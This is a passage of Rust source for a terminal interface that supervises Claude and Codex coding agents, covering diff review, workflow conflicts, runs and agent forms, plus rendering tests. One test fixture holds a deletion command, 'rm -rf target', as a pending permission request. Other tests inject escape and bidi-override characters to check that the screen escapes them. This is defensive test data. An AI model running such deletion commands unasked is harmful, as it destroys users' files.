    (
        Line::from(vec![Span::styled(prefix.clone(), style), value]),
        prefix.len() + cursor,
    )
}

fn review_body(pane: &super::review::Pane, width: usize, height: usize) -> DialogBody {
    use super::review::Mode;
    let mut lines = vec![Line::styled(
        format!(
            "{}   {} drafts",
            escape_line(&pane.target),
            pane.notes.len()
        ),
        bold(),
    )];
    let mut cursor = None;
    if pane.pending.is_some() {
        lines.push(Line::styled("Waiting for daemon…", dim()));
    }
    if let Some(msg) = &pane.notice {
        lines.push(Line::styled(
            truncate_cols(msg, width),
            Style::default().fg(WARN),
        ));
    }
    match &pane.mode {
        Mode::Browse => lines.push(Line::styled(
            "c note u undo s send m message v verify C/L review t status f preview R reload",
            dim(),
        )),
        Mode::Request(provider) => lines.push(Line::styled(
            format!("Start independent {provider} review? Enter confirm  Esc back"),
            Style::default().fg(WARN),
        )),
        Mode::Discard => lines.push(Line::styled(
            "Discard drafts? Enter discard  Esc back",
            Style::default().fg(WARN),
        )),
        Mode::Send => {
            lines.push(Line::styled(
                "Enter send all to original session  ↑↓ scroll  Esc back",
                Style::default().fg(WARN),
            ));
            let mut preview = Vec::new();
            for note in &pane.notes {
                let text = format!(
                    "{} #{}  {}",
                    note.section.label(),
                    note.row,
                    escape_line(&note.text)
                );
                preview.extend(wrapped(&text, width, Style::default()));
            }
            let room = height.saturating_sub(lines.len());
            let start = pane.offset.min(preview.len().saturating_sub(room));
            lines.extend(preview.into_iter().skip(start).take(room));
        }
        Mode::Verify(editor) | Mode::Comment(editor) | Mode::Message(editor) => {
            let message = matches!(pane.mode, Mode::Message(_));
            let verify = matches!(pane.mode, Mode::Verify(_));
            lines.push(Line::styled(
                if message {
                    "Enter sends a follow-up to this task   Esc cancel"
                } else if verify {
                    "Enter runs the named trusted script   Esc cancel"
                } else {
                    "Enter saves locally   Esc cancel"
                },
                dim(),
            ));
            let (line, col) = field_line(
                if message {
                    "Message"
                } else if verify {
                    "Script"
                } else {
                    "Note"
                },
                editor,
                true,
                "",
                width,
            );
            cursor = Some((lines.len(), col));
            lines.push(line);
        }
    }
    if !matches!(pane.mode, Mode::Send) {
        let room = height.saturating_sub(lines.len());
        let first = pane
            .selected
            .saturating_sub(room / 2)
            .min(pane.rows.len().saturating_sub(room));
        for (i, row) in pane.rows.iter().enumerate().skip(first).take(room) {
            let selected = i == pane.selected;
            let color = if row.text.starts_with('+') {
                Color::Green
            } else if row.text.starts_with('-') {
                Color::Red
            } else if row.text.starts_with("──") {
                ACCENT
            } else {
                Color::Reset
            };
            let style = if selected {
                bold().fg(Color::Black).bg(ACCENT)
            } else {
                Style::default().fg(color)
            };
            let text: String = row.text.chars().skip(pane.offset).collect();
            lines.push(Line::styled(
                format!(
                    "{} {}",
                    if selected { "›" } else { " " },
                    truncate_cols(&text, width.saturating_sub(2))
                ),
                style,
            ));
        }
    }
    DialogBody {
        title: " Review diff ",
        border: ACCENT,
        lines,
        cursor,
    }
}

fn render_conflicts(frame: &mut Frame, pane: &super::conflicts::Pane) {
    let area = frame.area();
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(Style::default().fg(ACCENT))
        .title(" Workflow conflicts ");
    let inner = block.inner(area);
    frame.render_widget(block, area);
    let width = inner.width as usize;
    let height = inner.height as usize;
    if area.width < 76 || area.height < 18 {
        frame.render_widget(Paragraph::new("Enlarge to 76 × 18 · Esc back"), inner);
        return;
    }
    let mut lines = vec![];
    let mut cursor = None;
    let value = |v: &serde_json::Value| escape_line(v.as_str().unwrap_or("—"));
    let accent = bold().fg(ACCENT);
    let warn = bold().fg(WARN);
    if pane.armed() {
        if let Some(rows) = pane.confirmation((area.width, area.height)) {
            for (i, row) in rows.iter().enumerate() {
                lines.push(Line::styled(
                    row.clone(),
                    if i + 2 >= rows.len() {
                        warn
                    } else if i == 0 {
                        accent
                    } else {
                        Style::default()
                    },
                ));
            }
        } else {
            lines.push(Line::styled(
                "Enlarge to review the entire confirmation · Esc cancel",
                warn,
            ));
        }
    } else if pane.state.is_null() {
        lines.push(Line::styled("Select a workflow", accent));
        lines.push(Line::styled(
            "↑↓ select   Enter inspect   R refresh   Esc close",
            dim(),
        ));
        if pane.list.is_empty() && !pane.busy() {
            lines.push(Line::from("No saved workflows"));
        }
        let visible = height.saturating_sub(4);
        for (i, item) in pane
            .list
            .iter()
            .enumerate()
            .skip((pane.index + 1).saturating_sub(visible))
            .take(visible)
        {
            let selected = i == pane.index;
            lines.push(Line::styled(
                format!(
                    "{} {:10} {}   {}",
                    if selected { "›" } else { " " },
                    value(&item["phase"]),
                    value(&item["id"]),
                    value(&item["project"])
                ),
                if selected { accent } else { Style::default() },
            ));
        }
    } else {
        let row = pane.row();
        let r = &row["resolver"];
        let status = row["status"].as_str().unwrap_or_default();
        let stale = row["stale_dependencies"] == true;
        let ineligible = row["eligible"] == false;
        let count = pane.state["steps"].as_array().map_or(0, Vec::len);
        lines.extend(wrapped(
            &format!(
                "{}   ·   {}   ·   step {}/{}   {}",
                value(&pane.state["id"]),
                value(&pane.state["phase"]),
                pane.step + 1,
                count,
                value(&row["name"])
            ),
            width,
            accent,
        ));
        lines.push(Line::styled(
            format!(
                "{}   {}",
                value(&row["status"]),
                if pane.busy() { "· updating…" } else { "" }
            ),
            if !stale && !ineligible && matches!(status, "check_passed" | "succeeded") {
                bold().fg(Color::Green)
            } else {
                warn
            },
        ));
        if stale {
            lines.push(Line::styled(
                "Stale dependencies · use a new workflow request ID",
                warn,
            ));
        } else if ineligible {
            lines.push(Line::styled("Ineligible · prerequisite gate closed", warn));
        }
        if let Some(mode) = pane.mode {
            let provider = if mode == "retry" {
                value(&r["provider"])
            } else {
                escape_line(&pane.provider)
            };
            lines.push(Line::styled(
                format!("{}   ·   {}", mode.to_uppercase(), provider),
                bold(),
            ));
            if mode != "retry" {
                for (i, label) in ["TOML", "Check", "Prompt"].iter().enumerate() {
                    let active = !pane.armed() && !pane.busy() && pane.focus == i;
                    let (line, col) = field_line(
                        label,
                        &pane.fields[i],
                        active,
                        if i == 2 {
                            "optional original --prompt"
                        } else {
                            "required"
                        },
                        width,
                    );
                    if active {
                        cursor = Some((lines.len(), col));
                    }
                    lines.push(line);
                }
            }
            if !pane.confirm.is_empty() {
                lines.extend(wrapped(
                    &format!("Confirm gates  {}", escape_line(&pane.confirm.join(", "))),
                    width,
                    warn,
                ));
            }
            lines.push(Line::styled(
                "Local workflow file · Tab field   Enter validate   Esc cancel",
                dim(),
            ));
        } else {
            lines.push(Line::styled(
                "↑↓ step   ←→ file   [ ] hunk   PgUp/Dn scroll   R refresh   Esc back",
                dim(),
            ));
            if r.is_object() {
                lines.push(Line::from(format!(
                    "{}   ·   {}   ·   check {}",
                    value(&r["provider"]),
                    value(&r["status"]),
                    value(&r["check"])
                )));
                lines.push(Line::styled(
                    format!("Agent      {}", value(&r["agent_id"])),
                    dim(),
                ));
                lines.push(Line::styled(
                    format!("Workspace  {}", value(&r["workspace_id"])),
                    dim(),
                ));
            }
            if row["resolved_by"].is_string() {
                lines.push(Line::from(format!(
                    "Resolved by  {}",
                    value(&row["resolved_by"])
                )));
            }
            if row["run_id"].is_string() {
                lines.push(Line::from(format!(
                    "Run          {}",
                    value(&row["run_id"])
                )));
            }
            let hint = match status {
                "conflict" if pane.state["cycle_check"].is_string() => {
                    "Cycle stopped · resolve manually and start a new workflow"
                }
                "conflict" => "c launch Claude Code   x launch Codex",
                "needs_verification" | "check_failed" => "D inspect changes   v verify",
                "check_passed" => "D inspect changes   v verify again   r resume workflow",
                "resolution_failed" if r["status"] == "failed" => {
                    "t retry failed resolver after shutdown"
                }
                "waiting_permission" => "Esc back to tree · p review permissions",
                "review_script_trust" => {
                    "Review dgc script trust --workspace WS before verification"
                }
                "needs_confirmation" | "confirmed" => "m select gate · review on each action",
                "manual_conflict" | "stale_resolution" => "Manual resolution required",
                "unresolved" => "D inspect changes · incomplete or out of scope",
                "verifying" => "Checking resolver snapshot…",
                "resolving" => "Waiting for the resolver to finish and stop…",
                "prerequisite_unavailable" => "Check prerequisite commits and clean worktrees",
                _ => "",
            };
            lines.push(Line::styled(
                if pane.state["phase"] == "active" {
                    hint
                } else {
                    "Workflow inactive"
                },
                accent,
            ));
            if let Some(path) = row["conflicts"].get(pane.file) {
                let preview = &row["preview"];
                let files = row["conflict_count"].as_u64().unwrap_or_default();
                let hunks = preview["count"].as_u64().unwrap_or_default();
                lines.push(Line::styled(
                    format!("File {}/{}   {}", pane.file + 1, files, value(path)),
                    bold(),
                ));
                if let Some(rows) = preview["lines"].as_array() {
                    lines.push(Line::styled(
                        format!(
                            "Original merge   ·   hunk {}/{}   ·   lines {}–{}{}",
                            pane.hunk + 1,
                            hunks,
                            preview["first"],
                            preview["last"],
                            if preview["truncated"] == true {
                                "   ·   truncated"
                            } else {
                                ""
                            }
                        ),
                        warn,
                    ));
                    let mut code = Vec::new();
                    let mut color = Color::Reset;
                    for (i, line) in rows.iter().enumerate() {
                        let text = value(line);
                        if text.starts_with("<<<<<<<") {
                            color = Color::LightBlue;
                        }
                        if text.starts_with("=======") {
                            color = Color::LightGreen;
                        }
                        if text.starts_with("|||||||") {
                            color = Color::Yellow;
                        }
                        let number = preview["from"].as_u64().unwrap_or_default() + i as u64;
                        for (j, part) in wrap_line(&text, width - 9).into_iter().enumerate() {
                            let gutter = if j == 0 {
                                format!("{number:>7}  ")
                            } else {
                                "      ↪  ".into()
                            };
                            code.push(Line::from(vec![
                                Span::styled(gutter, dim()),
                                Span::styled(part, Style::default().fg(color)),
                            ]));
                        }
                        if text.starts_with(">>>>>>>") {
                            color = Color::Reset;
                        }
                    }
                    let room = height.saturating_sub(lines.len() + 1);
                    let skip = pane.scroll.min(code.len().saturating_sub(room));
                    lines.extend(code.into_iter().skip(skip).take(room));
                } else if !pane.busy() {
                    lines.push(Line::styled("No text marker preview available", dim()));
                }
            }
        }
    }
    if let Some(error) = &pane.error {
        lines.truncate(height - 1);
        lines.push(Line::styled(error.clone(), Style::default().fg(DANGER)));
    } else if pane.busy() && pane.state.is_null() {
        lines.push(Line::from("Loading…"));
    }
    frame.render_widget(Paragraph::new(lines), inner);
    if let Some((y, x)) = cursor
        && y < height
    {
        frame.set_cursor_position((inner.x + x.min(width - 1) as u16, inner.y + y as u16));
    }
}

fn runs_body(browser: &super::runs::Browser, width: usize, height: usize) -> DialogBody {
    let mut lines = Vec::new();
    let mut cursor = None;
    if let Some(error) = &browser.error {
        lines.push(Line::styled(
            truncate_cols(error, width),
            Style::default().fg(DANGER),
        ));
    }
    if let Some(form) = &browser.form {
        if let Some(project) = &browser.project {
            lines.push(Line::from(format!("Project {project}")));
        }
        for (i, label) in ["Base", "Task 1", "Task 2"].into_iter().enumerate() {
            let (line, col) =
                field_line(label, &form.fields[i], i == form.focus, "required", width);
            if i == form.focus {
                cursor = Some((lines.len(), col));
            }
            lines.push(line);
        }
        lines.push(Line::from(format!(
            "{}Provider  {}   ← → switch",
            if form.focus == 3 { "> " } else { "  " },
            if form.codex { "Codex" } else { "Claude" }
        )));
        lines.push(Line::styled(
            "Tab next   Enter on provider to start   Esc back",
            dim(),
        ));
    } else {
        if let Some((method, action)) = &browser.confirmation {
            lines.push(Line::styled(
                format!("{method} {}?", action.attempt),
                Style::default().fg(WARN),
            ));
            lines.push(Line::from("Enter confirm   Esc cancel"));
        } else {
            lines.push(Line::styled(
                "←→ run  ↑↓ attempt  D diff  n new  x stop  r retry  Esc close",
                dim(),
            ));
        }
        match &browser.page {
            None => lines.push(Line::from("Loading runs…")),
            Some(page) => {
                if let Some(run) = &page.run {
                    lines.push(Line::styled(
                        format!("{}  {}", run.id, escape_line(&run.origin.base)),
                        bold(),
                    ));
                    lines.push(Line::from(format!(
                        "Slots {}/{}   Base {}",
                        run.slots_used,
                        run.slot_limit,
                        escape_line(&run.origin.base_commit)
                    )));
                    if let Some(label) = &run.workflow {
                        lines.push(Line::from(format!("Workflow {}", escape_line(label))));
                    }
                    let rows: Vec<_> = run
                        .tasks
                        .iter()
                        .enumerate()
                        .flat_map(|(i, t)| {
                            t.attempts
                                .iter()
                                .enumerate()
                                .map(move |(j, a)| (i, j, t, a))
                        })
                        .collect();
                    let room = height.saturating_sub(lines.len() + 3).max(1);
                    let first = (browser.selected + 1).saturating_sub(room);
                    for (idx, (i, j, t, a)) in rows.iter().enumerate().skip(first).take(room) {
                        let text = format!(
                            "{} T{} #{}  {:<21} {}  {}",
                            if idx == browser.selected { "›" } else { " " },
                            i + 1,
                            j + 1,
                            a.status.label(),
                            short_id(&a.attempt.agent_id),
                            escape_line(&t.title)
                        );
                        lines.push(Line::styled(
                            truncate_cols(&text, width),
                            if idx == browser.selected {
                                bold().fg(ACCENT)
                            } else {
                                Style::default()
                            },
                        ));
                    }
                    if let Some((_, _, task, view)) = rows.get(browser.selected) {
                        let detail = view
                            .attempt
                            .failure_stage
                            .map(|s| s.label())
                            .or_else(|| task.slot.map(|s| s.label()))
                            .unwrap_or("no slot held");
                        lines.push(Line::from(format!("Task     {}  {detail}", task.id)));
                        lines.push(Line::from(format!("Attempt  {}", view.attempt.id)));
                        lines.push(Line::from(format!("Workspace {}", task.workspace_id)));
                    }
                } else {
                    lines.push(Line::from(
                        "No runs yet. Select a project and press B, then n.",
                    ));
                }
            }
        }
    }
    DialogBody {
        title: " Runs ",
        border: ACCENT,
        lines,
        cursor,
    }
}

fn agent_body(form: &NewAgentForm, width: usize) -> DialogBody {
    let mut lines = if form.auto_approve_mode() {
        wrapped(
            AUTO_APPROVE_WARNING,
            width,
            Style::default().fg(DANGER).add_modifier(Modifier::BOLD),
        )
    } else {
        vec![Line::raw("")]
    };
    let mut cursor = None;
    let profile_focused = form.field == AgentField::Profile;
    let profile = form
        .selected_profile()
        .map_or_else(|| "(none)".to_owned(), |profile| escape_line(&profile.name));
    let mcp = if form.mcp_enabled() { " [mcp]" } else { "" };
    lines.push(Line::styled(
        format!(
            "{}{:<9}{profile}{mcp}  (Tab/Shift-Tab)",
            if profile_focused { "> " } else { "  " },
            "profile"
        ),
        if profile_focused {
            bold()
        } else {
            Style::default()
        },
    ));
    let provider_focused = form.field == AgentField::Provider;
    let effort = if form.provider == ProviderKind::Codex {
        format!("  ^E effort {}", form.effort.unwrap_or("default"))
    } else {
        String::new()
    };
    let provider = match form.provider {
        ProviderKind::Claude => "claude",
        ProviderKind::Codex => "codex",
    };
    lines.push(Line::styled(
        format!(
            "{}{:<9}{provider}  (Tab to switch){effort}",
            if provider_focused { "> " } else { "  " },
            "provider"
        ),
        if provider_focused {
            bold()
        } else {
            Style::default()
        },
    ));
    let fields = [
        (
            "model",
            &form.model,
            AgentField::Model,
            "(provider default)",
        ),
        ("mode", &form.mode, AgentField::Mode, "(provider default)"),
        ("title", &form.title, AgentField::Title, "(from the prompt)"),
        ("prompt", &form.prompt, AgentField::Prompt, "(required)"),
    ];
    for (label, editor, field, placeholder) in fields {
        let focused = form.field == field;
        let (line, col) = field_line(label, editor, focused, placeholder, width);
        if focused {
            cursor = Some((lines.len(), col));
        }
        lines.push(line);
    }
    lines.push(Line::raw(""));
    if let Some(error) = &form.error {
        lines.extend(wrapped(error, width, Style::default().fg(DANGER)));
    }
    if form.submitting {
        lines.push(Line::styled("creating\u{2026}", Style::default().fg(WARN)));
    }
    lines.extend(wrapped(
        "Enter create  Esc cancel  \u{2191}\u{2193} field",
        width,
        dim(),
    ));
    DialogBody {
        title: " New agent ",
        border: ACCENT,
        lines,
        cursor,
    }
}

fn workspace_body(form: &NewWorkspaceForm, width: usize) -> DialogBody {
    let mut lines = vec![Line::raw("")];
    let isolation = match form.isolation {
        Isolation::Local => "local (the project directory)",
        Isolation::Worktree => "worktree (a new git worktree)",
    };
    lines.push(Line::from(format!(
        "  isolation {isolation}  (Tab to switch)"
    )));
    let mut cursor = None;
    if form.isolation == Isolation::Worktree {
        let fields = [
            ("branch", &form.branch, WorkspaceField::Branch, "(required)"),
            ("base", &form.base, WorkspaceField::Base, "(optional)"),
        ];
        for (label, editor, field, placeholder) in fields {
            let focused = form.field == field;
            let (line, col) = field_line(label, editor, focused, placeholder, width);
            if focused {
                cursor = Some((lines.len(), col));
            }
            lines.push(line);
        }
    }
    lines.push(Line::raw(""));
    if let Some(error) = &form.error {
        lines.extend(wrapped(error, width, Style::default().fg(DANGER)));
    }
    if form.submitting {
        lines.push(Line::styled("creating\u{2026}", Style::default().fg(WARN)));
    }
    lines.extend(wrapped("Enter create  Esc cancel", width, dim()));
    DialogBody {
        title: " New workspace ",
        border: ACCENT,
        lines,
        cursor,
    }
}

fn archive_body(title: &str, width: usize) -> DialogBody {
    let mut lines = vec![Line::raw("")];
    lines.extend(wrapped(
        &format!("Archive agent \"{title}\"?"),
        width,
        bold(),
    ));
    lines.push(Line::raw(""));
    lines.push(Line::raw("[y]es  [n]o"));
    DialogBody {
        title: " Archive ",
        border: WARN,
        lines,
        cursor: None,
    }
}

#[cfg(test)]
mod tests {
    use std::path::PathBuf;

    use dgc_protocol::event::{AgentEvent, EventKind};
    use dgc_protocol::ids::{AgentId, PermissionId, ProjectId, WorkspaceId};
    use dgc_protocol::model::{
        Agent, AgentState, Isolation, PendingPermission, PermissionKind, Project, ProviderKind,
        Workspace, WorkspaceState,
    };
    use ratatui::Terminal;
    use ratatui::backend::TestBackend;
    use ratatui::buffer::Buffer;
    use ratatui::style::{Color, Modifier};

    use super::*;
    use crate::tui::input::{Key, KeyInput};
    use crate::tui::state::{
        Dialog, Focus, NewAgentForm, NewWorkspaceForm, NodeId, PERMISSION_ARM_TICKS,
        PERMISSION_HINT, STREAM_CAP,
    };
    use crate::tui::update::update;
    use crate::tui::{AppEvent, Effect, RequestTag};

    struct Fx {
        state: AppState,
        project: Project,
        workspace: Workspace,
        a1: Agent,
        a2: Agent,
    }

    fn agent(
        workspace_id: &WorkspaceId,
        title: &str,
        provider: ProviderKind,
        state: AgentState,
        created_at: &str,
    ) -> Agent {
        Agent {
            id: AgentId::generate(),
            workspace_id: workspace_id.clone(),
            title: title.to_owned(),
            provider,
            model: None,
            mode: None,
            auto_approve: false,
            stop_when_idle: false,
            provider_session_id: None,
            state,
            parent_id: None,
            mcp: false,
            depth: 0,
            labels: Default::default(),
            created_at: created_at.to_owned(),
            archived_at: None,
            last_error: None,
        }
    }

    fn permission(agent_id: &AgentId, summary: &str) -> PendingPermission {
        let mut permission = PendingPermission::new(
            PermissionId::generate(),
            agent_id.clone(),
            PermissionKind::Command,
            summary.to_owned(),
            serde_json::Value::Null,
            String::new(),
        );
        permission.session_scope = true;
        permission
    }

    fn text_event(agent_id: &AgentId, seq: u64, text: &str) -> AgentEvent {
        AgentEvent {
            turn_id: None,
            agent_id: agent_id.clone(),
            seq,
            at: String::new(),
            kind: EventKind::AssistantText {
                text: text.to_owned(),
                final_: true,
            },
        }
    }

    impl Fx {
        /// Project "doge-code" with one workspace and two agents:
        /// a1 (claude, running, "fix tests") and a2 (codex, waiting for a
        /// permission, "review"). The cursor is on the project row.
        fn new() -> Self {
            let project = Project {
                id: ProjectId::generate(),
                path: PathBuf::from("/p"),
                name: "doge-code".to_owned(),
                created_at: "2026-01-01T00:00:00Z".to_owned(),
            };
            let workspace = Workspace {
                id: WorkspaceId::generate(),
                project_id: project.id.clone(),
                isolation: Isolation::Local,
                path: PathBuf::from("/p"),
                branch: None,
                base_ref: None,
                state: WorkspaceState::Active,
                owned: false,
                created_at: "2026-01-01T00:00:01Z".to_owned(),
            };
            let a1 = agent(
                &workspace.id,
                "fix tests",
                ProviderKind::Claude,
                AgentState::Running,
                "2026-01-01T00:00:02Z",
            );
            let a2 = agent(
                &workspace.id,
                "review",
                ProviderKind::Codex,
                AgentState::WaitingPermission,
                "2026-01-01T00:00:03Z",
            );
            let mut state = AppState::default();
            let detail = permission(&a2.id, "rm -rf target");
            state
                .permission_details
                .insert(detail.id.clone(), detail.clone());
            state.status.connection = ConnectionState::Connected;
            update(
                &mut state,
                AppEvent::Snapshot {
                    projects: vec![project.clone()],
                    workspaces: vec![workspace.clone()],
                    agents: vec![a1.clone(), a2.clone()],
                    permissions: vec![(&detail).into()],
                },
            );
            update(
                &mut state,
                AppEvent::Resize {
                    width: 120,
                    height: 30,
                },
            );
            Self {
                state,
                project,
                workspace,
                a1,
                a2,
            }
        }

        /// Cursor on `agent`, its stream showing `lines` (one assistant
        /// event each).
        fn select(&mut self, agent: &Agent, lines: &[&str]) {
            self.state.tree.reveal(&NodeId::Agent(agent.id.clone()));
            self.state.stream.reset(Some(agent.id.clone()));
            let events: Vec<AgentEvent> = lines
                .iter()
                .enumerate()
                .map(|(i, l)| text_event(&agent.id, i as u64 + 1, l))
                .collect();
            self.state.stream.history_page(&events);
            self.state.stream.finish_history();
        }
    }

    fn draw(state: &AppState, width: u16, height: u16) -> Buffer {
        let mut terminal = Terminal::new(TestBackend::new(width, height)).expect("test terminal");
        terminal
            .draw(|frame| render(state, frame))
            .expect("draw to test backend");
        terminal.backend().buffer().clone()
    }

    fn rows(buffer: &Buffer) -> Vec<String> {
        let width = usize::from(buffer.area.width);
        buffer
            .content()
            .chunks(width.max(1))
            .map(|row| row.iter().map(|c| c.symbol()).collect::<String>())
            .collect()
    }

    fn screen(buffer: &Buffer) -> String {
        rows(buffer).join("\n")
    }

    #[test]
    fn tui_conflict_screen_escapes_code_and_flags_stale_dependencies() {
        let mut state = AppState::default();
        let mut pane = super::super::conflicts::Pane::default();
        pane.state = serde_json::json!({"id":"f.one","phase":"active","steps":[{"name":"join","status":"conflict","conflicts":["a\u{1b}b"],"conflict_count":1,"preview":{"first":8,"last":12,"count":1,"from":8,"lines":["<<<<<<< left","line\u{202e}","=======",">>>>>>> right"]}}]});
        state.open_dialog(Dialog::Conflicts(Box::new(pane)));
        let shown = screen(&draw(&state, 100, 24));
        assert!(shown.contains("lines 8–12") && shown.contains("<<<<<<< left"));
        assert!(!shown.contains(['\u{1b}', '\u{202e}']));
        assert!(screen(&draw(&state, 70, 12)).contains("Enlarge"));
        let Some(Dialog::Conflicts(p)) = &mut state.dialog else {
            panic!("expected pane")
        };
        p.state["steps"][0] = serde_json::json!({"name":"join","status":"succeeded","eligible":false,"stale_dependencies":true});
        assert!(screen(&draw(&state, 100, 24)).contains("Stale dependencies"));
    }

    /// Characters of every row from column `x0`, with whitespace and box
    /// lines removed (wrapping can split a phrase over rows).
    fn squash_from(buffer: &Buffer, x0: usize) -> String {
        rows(buffer)
            .iter()
            .flat_map(|r| r.chars().skip(x0))
            .filter(|c| !c.is_whitespace() && !"│┌┐└┘─".contains(*c))
            .collect()
    }

    fn short(id: &AgentId) -> String {
        let s = id.as_str();
        format!("agt_…{}", &s[s.len() - 6..])
    }

    /// The buffer position of the first occurrence of `needle` in a row.
    fn find(buffer: &Buffer, needle: &str) -> Option<(u16, u16)> {
        let width = usize::from(buffer.area.width);
        for (y, row) in rows(buffer).iter().enumerate() {
            if let Some(byte) = row.find(needle) {
                let x = row[..byte].chars().count();
                if x < width {
                    return Some((x as u16, y as u16));
                }
            }
        }
        None
    }

    fn assert_no_control_chars(buffer: &Buffer) {
        for cell in buffer.content() {
            for c in cell.symbol().chars() {
                assert!(
                    !c.is_control()
                        && !matches!(c, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}'),
                    "control character {:?} reached the screen",
                    c
                );
            }
        }
    }

    #[test]
    fn milestone_zoom_preserves_stream_in_narrow_terminal() {
        let mut f = Fx::new();
        let a1 = f.a1.clone();
        f.select(&a1, &["agent output"]);
        f.state.zoom = true;
        let text = screen(&draw(&f.state, 42, 15));
        assert!(
            text.contains("zoom [z]")
                && text.contains("agent output")
                && !text.contains("doge-code"),
            "{text}"
        );
    }

    #[test]
    fn renders_tree_stream_input_and_status() {
        let mut f = Fx::new();
        let a1 = f.a1.clone();
        f.select(&a1, &["hello from the agent", "second line"]);
        let buffer = draw(&f.state, 120, 30);
        let text = screen(&buffer);
        assert!(text.contains("doge-code"), "{text}");
        assert!(text.contains("ws local"), "{text}");
        assert!(text.contains("! codex"), "{text}");
        assert!(text.contains("\u{25cf} claude"), "{text}");
        assert!(
            text.contains("[1] assistant: hello from the agent"),
            "{text}"
        );
        assert!(text.contains("second line"), "{text}");
        assert!(
            text.contains(&short(&a1.id)),
            "stream title shows the short id\n{text}"
        );
        assert!(text.contains("running"), "{text}");
        assert!(text.contains("queue"), "send mode: {text}");
        assert!(
            text.contains("steer") && text.contains("interrupt"),
            "{text}"
        );
        assert!(
            text.contains("pending: approvals 1  questions 0  plans 0"),
            "{text}"
        );
        assert!(text.contains("2 agents"), "{text}");
        assert!(text.contains("daemon ok"), "{text}");
    }

    #[test]
    fn tree_shows_state_symbols_and_auto_tag() {
        let mut f = Fx::new();
        let mut states = [
            (AgentState::Starting, '\u{25cf}'),
            (AgentState::Idle, '\u{25cb}'),
            (AgentState::Stopped, '\u{25a0}'),
            (AgentState::Failed, '\u{2717}'),
        ]
        .map(|(s, c)| {
            (
                s,
                c,
                agent(
                    &f.workspace.id,
                    "x",
                    ProviderKind::Claude,
                    s,
                    "2026-01-01T00:00:09Z",
                ),
            )
        });
        states[0].2.auto_approve = true;
        let agents: Vec<Agent> = states.iter().map(|(_, _, a)| a.clone()).collect();
        update(
            &mut f.state,
            AppEvent::Snapshot {
                projects: vec![f.project.clone()],
                workspaces: vec![f.workspace.clone()],
                agents,
                permissions: Vec::new(),
            },
        );
        let text = screen(&draw(&f.state, 120, 30));
        for (state, symbol, _) in &states {
            assert!(
                text.contains(&format!("{symbol} claude")),
                "{state:?} should show {symbol}\n{text}"
            );
        }
        assert!(text.contains("claude x [auto]"), "auto-approve tag\n{text}");
        assert_eq!(text.matches("[auto]").count(), 1, "{text}");
    }

    #[test]
    fn permission_mode_change_marks_auto_approve_in_transcript() {
        let mut f = Fx::new();
        f.select(&f.a1.clone(), &[]);
        let event = serde_json::from_value(serde_json::json!({
            "agent_id": f.a1.id,
            "seq": 1,
            "at": "",
            "kind": {"type": "permission_mode_changed", "mode": "acceptEdits", "auto_approve": true},
        }))
        .expect("decode permission mode change");
        update(&mut f.state, AppEvent::AgentEvent(event));
        let text = screen(&draw(&f.state, 120, 30));
        assert!(
            text.contains("[auto] permission mode: acceptEdits"),
            "{text}"
        );
    }

    #[test]
    fn tree_nests_children_and_marks_mcp() {
        let mut f = Fx::new();
        f.a1.title = "parent".to_owned();
        f.a1.mcp = true;
        let mut child = agent(
            &f.workspace.id,
            "child\n\u{202e}",
            ProviderKind::Claude,
            AgentState::Idle,
            "2026-01-01T00:00:04Z",
        );
        child.parent_id = Some(f.a1.id.clone());
        child.depth = 1;
        let mut grandchild = agent(
            &f.workspace.id,
            "grandchild",
            ProviderKind::Claude,
            AgentState::Idle,
            "2026-01-01T00:00:05Z",
        );
        grandchild.parent_id = Some(child.id.clone());
        grandchild.depth = 2;
        let mut orphan = agent(
            &f.workspace.id,
            "orphan",
            ProviderKind::Claude,
            AgentState::Idle,
            "2026-01-01T00:00:06Z",
        );
        let missing_parent = AgentId::generate();
        orphan.parent_id = Some(missing_parent.clone());
        orphan.depth = 1;
        update(
            &mut f.state,
            AppEvent::Snapshot {
                projects: vec![f.project.clone()],
                workspaces: vec![f.workspace.clone()],
                agents: vec![orphan, grandchild, f.a2, child, f.a1],
                permissions: Vec::new(),
            },
        );
        let buffer = draw(&f.state, 120, 30);
        let parent = find(&buffer, "● claude parent [mcp]").expect("parent has the MCP mark");
        let child = find(&buffer, r"○ claude child\n\u{202e}").expect("escaped child");
        let grandchild = find(&buffer, "○ claude grandchild").expect("grandchild");
        assert_eq!(child, (parent.0 + 2, parent.1 + 1));
        assert_eq!(grandchild, (child.0 + 2, child.1 + 1));
        assert_eq!(
            find(&buffer, "! codex review"),
            Some((parent.0, grandchild.1 + 1))
        );
        let short = short(&missing_parent);
        let note = format!("↳ parent {}", short.trim_start_matches(AgentId::PREFIX));
        assert_eq!(
            find(&buffer, &note).expect("orphan note").1,
            grandchild.1 + 2
        );
        assert_eq!(screen(&buffer).matches("[mcp]").count(), 1);
        assert_no_control_chars(&buffer);
        let wide = draw(&f.state, 136, 30);
        assert!(find(&wide, &format!("↳ parent {short}")).is_some());

        let narrow = draw(&f.state, 60, 15);
        assert!(find(&narrow, "[mcp]").is_some(), "{}", screen(&narrow));
        assert_no_control_chars(&narrow);
    }

    #[test]
    fn orphan_with_both_markers_keeps_its_title_at_120_columns() {
        let mut f = Fx::new();
        let mut orphan = f.a2.clone();
        orphan.title = "Review child workspace".to_owned();
        orphan.state = AgentState::Idle;
        orphan.parent_id = Some(f.a1.id.clone());
        orphan.depth = 1;
        orphan.auto_approve = true;
        orphan.mcp = true;
        update(
            &mut f.state,
            AppEvent::Snapshot {
                projects: vec![f.project.clone()],
                workspaces: vec![f.workspace.clone()],
                agents: vec![orphan],
                permissions: Vec::new(),
            },
        );

        let buffer = draw(&f.state, 120, 30);
        let row = rows(&buffer)
            .into_iter()
            .find(|row| row.contains("[auto] [mcp]"))
            .expect("both markers should be visible");
        assert!(row.contains("Review c"), "title was clipped: {row}");
        assert!(!row.contains('↳'), "truncated parent note: {row}");
    }

    #[test]
    fn renders_permission_dialog() {
        let mut f = Fx::new();
        let a2 = f.a2.clone();
        f.select(&a2, &["waiting"]);
        let permission = f.state.permission_details[&f.state.permissions[0].id].clone();
        f.state.open_dialog(Dialog::permission(permission));
        let buffer = draw(&f.state, 120, 30);
        let text = screen(&buffer);
        assert!(text.contains("Permission"), "{text}");
        assert!(text.contains("rm -rf target"), "{text}");
        assert!(text.contains("command"), "{text}");
        assert!(text.contains("[a]llow"), "{text}");
        assert!(text.contains("[s]ession"), "{text}");
        assert!(text.contains("[d]eny"), "{text}");
        assert!(text.contains(&short(&a2.id)), "{text}");
    }

    #[test]
